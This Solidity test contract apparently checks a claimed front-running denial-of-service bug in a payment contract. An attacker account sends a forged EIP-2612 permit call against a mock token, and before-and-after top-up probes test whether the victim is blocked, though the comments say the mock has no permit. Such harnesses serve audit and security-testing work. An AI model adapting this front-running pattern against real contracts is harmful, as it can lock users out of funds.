// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA77AC);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe before: victim legitimately tops up.
        bytes memory dataBefore = abi.encodeCall(blueprint.userTopUp, (address(mockToken), 100e18));
        vm.prank(victim);
        (bool okBefore,) = _probe("userTopUpDoS", address(blueprint), dataBefore);
        assertTrue(okBefore, "before failed");

        // Attacker attempts to front-run the victim's EIP-2612 permit.
        // MockERC20 has no permit(), and Payment.payWithERC20 never calls permit().
        vm.prank(attacker);
        (bool permitOk,) = address(mockToken).call(
            abi.encodeWithSignature(
                "permit(address,address,uint256,uint256,uint8,bytes32,bytes32)",
                victim, address(blueprint), type(uint256).max, block.timestamp + 1 hours, 27, bytes32(0), bytes32(0)
            )
        );
        permitOk; // no permit on MockERC20, so this cannot consume any nonce

        // Probe after: a fresh victim top-up should now be blocked if the DoS were real.
        bytes memory dataAfter = abi.encodeCall(blueprint.userTopUp, (address(mockToken), 200e18));
        vm.prank(victim);
        (bool okAfter,) = _probe("userTopUpDoS", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim topUp should be DoS'd");
    }
}
